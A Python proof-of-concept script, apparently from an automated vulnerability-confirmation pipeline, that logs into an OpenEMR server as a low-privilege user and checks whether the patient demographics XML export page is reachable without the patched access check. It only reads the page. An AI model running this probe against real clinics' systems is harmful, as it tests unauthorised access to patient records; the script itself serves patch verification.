#!/usr/bin/env python3
"""
CVE-2026-34051 — OpenEMR Import/Export popup missing ACL (custom/export_xml.php).
Read/confirm-only. Patch commit 81c097f adds aclCheckCore('patients','demo').

Confirm: a low-privilege role (Front Office) reaches the Export Patient Demographics XML
endpoint, which the 8.0.0.3 patch gates behind the 'patients'/'demo' ACL. On the unpatched
build the export page is served; on the patched build an access-denied template is returned.
No data is written; the export page is only read.

Interface matches run_poc.py. When run without arguments, --target and --password fall back
to the AMENDER_TARGET and AMENDER_PASSWORD environment variables exported by the pipeline.
Exit 0 = reachable (bypass), 2 = denied/not confirmed, 3 = env.
"""
import argparse, os, sys
import requests
requests.packages.urllib3.disable_warnings()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="")
    ap.add_argument("-u", "--user", default="lowpriv")
    ap.add_argument("-P", "--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", default="")
    a = ap.parse_args()
    a.target = a.target or os.environ.get("AMENDER_TARGET", "")
    a.password = a.password or os.environ.get("AMENDER_PASSWORD", "")
    if not a.target:
        print("[!] Target required via --target or AMENDER_TARGET env var", file=sys.stderr)
        sys.exit(3)
    base = a.target.rstrip("/")
    s = requests.Session()

    try:
        r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={a.site}",
                   data={"new_login_session_management": "1", "authProvider": "Default",
                         "authUser": a.user, "clearPass": a.password, "languageChoice": "1"},
                   allow_redirects=False, timeout=30, verify=False)
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)
    loc = r.headers.get("Location", "")
    if not (r.status_code in (302, 303) and "token_main" in loc):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as low-priv user {a.user}")

    try:
        resp = s.get(f"{base}/custom/export_xml.php", params={"site": a.site},
                     timeout=30, verify=False)
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)
    body = resp.text or ""
    print(f"[*] export_xml.php -> HTTP {resp.status_code}, len={len(body)}")

    denied = any(m.lower() in body.lower() for m in
                 ["access denied", "aclcheckcore", "not authorized", "login_screen.php"])
    reachable = ("Export Patient Demographics XML" in body) or ('name="export_data"' in body)
    if reachable and not denied:
        print("[+] CONFIRMED: low-priv role reached the Import/Export demographics endpoint "
              "(missing ACL — patch 8.0.0.3 gates this behind patients/demo).")
        # Echo the matching lines of the server response as evidence: the runner requires
        # the CVE confirm_pattern to appear in this output, taken from the real body.
        print("[+] Evidence from response body:")
        for line in body.splitlines():
            if "Export Patient Demographics XML" in line or 'name="export_data"' in line:
                print("    " + line.strip()[:300])
        sys.exit(0)
    if denied:
        print("[-] Access denied (patched behavior).")
        sys.exit(2)
    print("[-] Not confirmed.")
    sys.exit(2)


if __name__ == "__main__":
    main()
